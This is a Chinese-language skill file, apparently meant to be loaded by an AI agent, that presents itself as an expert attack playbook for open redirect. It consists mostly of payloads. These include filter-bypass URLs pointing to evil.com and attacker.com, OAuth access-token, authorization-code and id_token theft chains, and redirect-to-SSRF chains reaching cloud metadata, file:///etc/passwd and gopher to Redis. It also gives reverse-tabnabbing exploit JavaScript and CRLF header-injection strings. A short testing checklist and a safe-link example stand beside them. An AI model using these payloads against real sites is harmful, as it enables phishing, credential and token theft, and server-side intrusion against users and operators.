---
name: open-redirect
description: >-
  开放重定向——URL 参数、表单 action、JS sink 控制跳转目标并可重定向至攻击者域时用。
category: web
layer: technique
tags: [technique, web, open, redirect]
---

# 技能：开放重定向 —— 专家攻击剧本

> **加载判据**：开放重定向技术。
## 1. 核心概念

当应用将来自用户输入、未经校验的 URL 用于重定向用户时，就发生了开放重定向。受信任的域名成了钓鱼或窃取 token 的“跳板”。

```
https://trusted.com/redirect?url=https://evil.com
→ 用户在链接中看到 trusted.com → 点击 → 落到 evil.com
```## 2. 寻找重定向参数

### 常见参数名

```text
?url=           ?redirect=      ?next=          ?dest=
?destination=   ?redir=         ?return=        ?returnUrl=
?go=            ?forward=       ?target=        ?out=
?continue=      ?link=          ?view=          ?to=
?ref=           ?callback=      ?path=          ?rurl=
```

### 服务端 sink

```
HTTP 301/302 Location header
PHP: header("Location: $input")
Python: redirect(input)
Java: response.sendRedirect(input)
Node: res.redirect(input)
```

### 客户端（JavaScript）sink

```javascript
window.location = input
window.location.href = input
window.location.replace(input)
window.open(input)
document.location = input
```## 3. 过滤绕过技术

| 校验方式 | 绕过 |
|---|---|
| 检查 URL 是否以 `/` 开头 | `//evil.com`（协议相对） |
| 检查域名是否包含 `trusted.com` | `evil.com?trusted.com` 或 `trusted.com.evil.com` |
| 拦截 `http://` | `//evil.com`、`https://evil.com`、`\/\/evil.com` |
| 检查 URL 是否以 `https://trusted.com` 开头 | `https://trusted.com@evil.com`（userinfo） |
| 正则 `^/[^/]`（仅相对路径） | `/\evil.com`（某些浏览器把反斜杠当作路径） |
| Django `endswith('target.com')` | `http://evil.com/www.target.com` —— URL 路径以目标域名结尾 |
| 按域名后缀做白名单 | 对 `*.trusted.com` 做子域名接管 |

```text
# 协议相对：
//evil.com

# userinfo 绕过：
https://trusted.com@evil.com

# 反斜杠技巧：
/\evil.com
/\/evil.com

# URL 编码：
https://trusted.com/%2F%2Fevil.com

# Django endswith 绕过：
http://evil.com/www.target.com
http://evil.com?target.com

# 受信任站点的双重重定向（例如通过百度链接服务）：
https://link.target.com/?url=http://evil.com

# 特殊字符混淆：
http://evil.com#@trusted.com        # fragment 作为 authority
http://evil.com?trusted.com         # 查询字符串混淆
http://trusted.com%00@evil.com      # 空字节截断

# URL 中的制表符/换行符（浏览器忽略空白）：
java%09script:alert(1)
```## 4. 利用链

### 钓鱼放大

攻击者发送：`https://bigbank.com/redirect?url=https://bigbank-login.evil.com`
受害者看到 `bigbank.com` → 点击 → 在克隆站点上输入凭据。

### OAuth token 窃取

如果 OAuth 的 `redirect_uri` 在授权域名上允许开放重定向：
```
/authorize?redirect_uri=https://trusted.com/redirect?url=https://evil.com
→ 授权码或 token 被追加到 evil.com 的 URL 上
→ 攻击者从 URL fragment 或查询中捕获 token
```

### CSRF Referer 绕过

某些 CSRF 防护会检查 `Referer` 头是否包含受信任域名：
```
1. 攻击者页面链接到：https://trusted.com/redirect?url=https://trusted.com/change-email
2. 重定向保留了来自 trusted.com 的 Referer
3. CSRF 防护通过，因为 Referer = trusted.com
```

### 通过重定向实现 SSRF

当服务器会跟随重定向时：
```
?url=https://attacker.com/redirect-to-internal
# attacker.com 返回 302 → http://169.254.169.254/
# 服务器跟随重定向 → SSRF 到元数据端点
```## 5. 测试清单

```
□ 识别所有触发重定向的 URL 参数
□ 测试外部域名：?url=https://evil.com
□ 测试协议相对：?url=//evil.com
□ 测试 userinfo 绕过：?url=https://trusted.com@evil.com
□ 测试反斜杠：?url=/\evil.com
□ 测试 JavaScript sink：?url=javascript:alert(1)（基于 DOM）
□ 检查 OAuth 流程中的 redirect_uri 开放重定向
□ 验证重定向是否在 URL 中保留 auth token
```## 6. Tabnabbing（反向标签页劫持）

### 概念

当一个链接使用 `target="_blank"` 打开新标签页，却没有 `rel="noopener"` 时：

- 新页面可以访问 `window.opener`
- 它可以重定向原始页面：`window.opener.location = "https://phishing.com/login"`
- 用户回到“原始”标签页 → 看到伪造的登录页 → 输入凭据

### 检测

```html
<!-- 易受攻击：-->
<a href="https://external.com" target="_blank">点击这里</a>

<!-- 安全：-->
<a href="https://external.com" target="_blank" rel="noopener noreferrer">点击这里</a>
```

### 利用

```javascript
// 在攻击者控制的页面上（通过 target="_blank" 打开）：
if (window.opener) {
    window.opener.location = "https://phishing.com/fake-login.html";
}
```

### 寻找位置

- 用户生成内容中的链接（论坛、评论、个人资料）
- 指向外部域名的 `target="_blank"` 链接
- 在新标签页中打开的 PDF 查看器、文档预览
## 7. 开放重定向 → OAuth token 窃取（详细链）

### 7.1 OAuth 隐式流程

在隐式流程中，access token 在 URL fragment 中返回（`#access_token=...`）。如果 `redirect_uri` 在授权域名上允许开放重定向：

```text
/authorize?response_type=token
  &client_id=CLIENT
  &redirect_uri=https://target.com/callback/../redirect?url=https://evil.com
  &scope=read

流程：
1. 用户认证 → 授权服务器重定向到：
   https://target.com/redirect?url=https://evil.com#access_token=SECRET
2. 开放重定向触发 → 浏览器导航到：
   https://evil.com#access_token=SECRET
3. 攻击者页面读取 location.hash → 捕获 access token
```

### 7.2 授权码流程

授权码以查询参数形式发送。如果重定向链保留了查询参数：

```text
/authorize?response_type=code
  &client_id=CLIENT
  &redirect_uri=https://target.com/callback%2f..%2fredirect%3furl%3dhttps://evil.com

流程：
1. 授权服务器校验 redirect_uri 前缀 → 匹配 https://target.com/
2. 重定向到：https://target.com/redirect?url=https://evil.com&code=AUTH_CODE
3. 开放重定向将受害者送到：https://evil.com?code=AUTH_CODE
4. 攻击者用授权码换取 access token
```

### 7.3 OIDC id_token fragment 泄露

```text
/authorize?response_type=id_token
  &client_id=CLIENT
  &redirect_uri=https://target.com/cb
  &nonce=NONCE

如果 redirect_uri 指向开放重定向端点：
→ fragment 中的 id_token 被发送给攻击者
→ 攻击者拿到已签名的身份断言
→ 可以在任何接受该 IdP 的 RP 上以受害者身份认证
```

### 7.4 redirect_uri 校验绕过模式

```text
redirect_uri=https://target.com/callback/../open-redirect?url=evil.com
redirect_uri=https://target.com/callback?next=https://evil.com
redirect_uri=https://target.com/callback%23@evil.com
redirect_uri=https://target.com/callback/../../redirect
redirect_uri=https://target.com/callback#@evil.com
```## 8. 开放重定向 → SSRF 链

### 服务端重定向跟随

当服务端组件会跟随 HTTP 重定向时（例如 URL 预览、链接展开、webhook、图片抓取）：

```text
1. 向服务端抓取器提交 URL：http://attacker.com/redirect
2. attacker.com 响应：302 Location: http://169.254.169.254/latest/meta-data/
3. 服务器跟随重定向 → SSRF 到云元数据端点
4. 响应（IAM 凭据）返回给攻击者，或在预览中可见
```

### 多跳重定向绕过过滤

```text
1. 服务器拦截对 169.254.169.254 的直接请求
2. 提交：http://attacker.com/r1
3. r1 → 302 → http://attacker.com/r2（同域名，通过过滤）
4. r2 → 302 → http://169.254.169.254/（内网，不再复查过滤）
```

### DNS rebinding 变体

```text
1. attacker.com 解析到攻击者的公网 IP（TTL=0）
2. 服务器解析 attacker.com → 公网 IP → 通过 SSRF 过滤
3. 连接建立，但 HTTP 重定向又指向 attacker.com
4. 第二次 DNS 解析：attacker.com 现在解析到 169.254.169.254
5. 服务器跟随重定向到内网地址
```

### 通过重定向协议扩大范围

```text
http://attacker.com/redirect → gopher://127.0.0.1:6379/...  （Redis SSRF）
http://attacker.com/redirect → file:///etc/passwd            （本地文件读取）
http://attacker.com/redirect → dict://127.0.0.1:11211/       （Memcached）
```

并非所有 HTTP 客户端都会跟随跨协议重定向，但 `curl`（默认）和某些库会。
## 9. URL 解析器混淆导致重定向绕过

当重定向校验函数解析 URL 的方式与最终处理它的浏览器或服务器不同时：

### 协议相对 URL

```text
//attacker.com
→ 浏览器：https://attacker.com（继承当前页面的协议）
→ 某些校验器：相对路径 "/attacker.com"（错误）
```

### 反斜杠混淆

```text
\/\/attacker.com
/\/attacker.com
→ 许多浏览器会把 URL 中的 \ 规范化为 /
→ 把 \ 当作路径字符的校验器可能放行
```

### userinfo 段滥用

```text
//attacker.com\@target.com
→ 浏览器：导航到 attacker.com（@ 是 userinfo 分隔符）
→ 校验器在字符串中看到 "target.com" → 通过白名单检查

//target.com@attacker.com
→ 浏览器：userinfo=target.com，host=attacker.com
→ 校验器检查“以 target.com 开头” → 通过

https://target.com%2F@attacker.com
→ URL 解码后：target.com/ 作为 userinfo，host=attacker.com
```

### 双重编码

```text
//attacker%252ecom
→ 第一次解码：//attacker%2ecom（通过校验器）
→ 第二次解码（由服务器/浏览器）：//attacker.com（实际重定向）
```

### CRLF 注入 + 重定向

```text
/%0d%0aLocation:%20https://attacker.com
→ 如果服务器在头部上下文中回显该路径：
   HTTP/1.1 302 Found
   Location: /
   Location: https://attacker.com  ← 注入的头部生效
```

### fragment 混淆

```text
https://target.com#@attacker.com
→ 浏览器：host=target.com，fragment=@attacker.com
→ 但某些基于 JS 的重定向：window.location = url → 处理方式可能不同

https://attacker.com#.target.com
→ 校验器：在字符串中看到 "target.com" → 通过
→ 浏览器：导航到 attacker.com（导航时忽略 fragment）
```

### 特殊字符

```text
https://attacker.com%E3%80%82target.com
→ Unicode 表意句号 (U+3002) —— 某些解析器视其为点号
→ 浏览器的规范化方式可能与校验器不同

https://attacker。com    (U+3002 全角句号)
https://attacker．com    (U+FF0E 全角句号)
```

### URL 解析器差异综合表

| payload | 校验器看到 | 浏览器导航到 |
|---------|---------------|---------------------|
| `//evil.com` | 相对路径 | `https://evil.com` |
| `\/\/evil.com` | 路径 `\/\/evil.com` | `https://evil.com` |
| `//evil.com\@target.com` | 包含 `target.com` | `https://evil.com` |
| `//target.com@evil.com` | 以 `target.com` 开头 | `https://evil.com` |
| `/%0d%0aLocation: https://evil.com` | 路径字符串 | 头部注入 → 重定向 |
| `//evil%252ecom` | `evil%2ecom`（不是域名） | `evil.com`（双重解码后） |
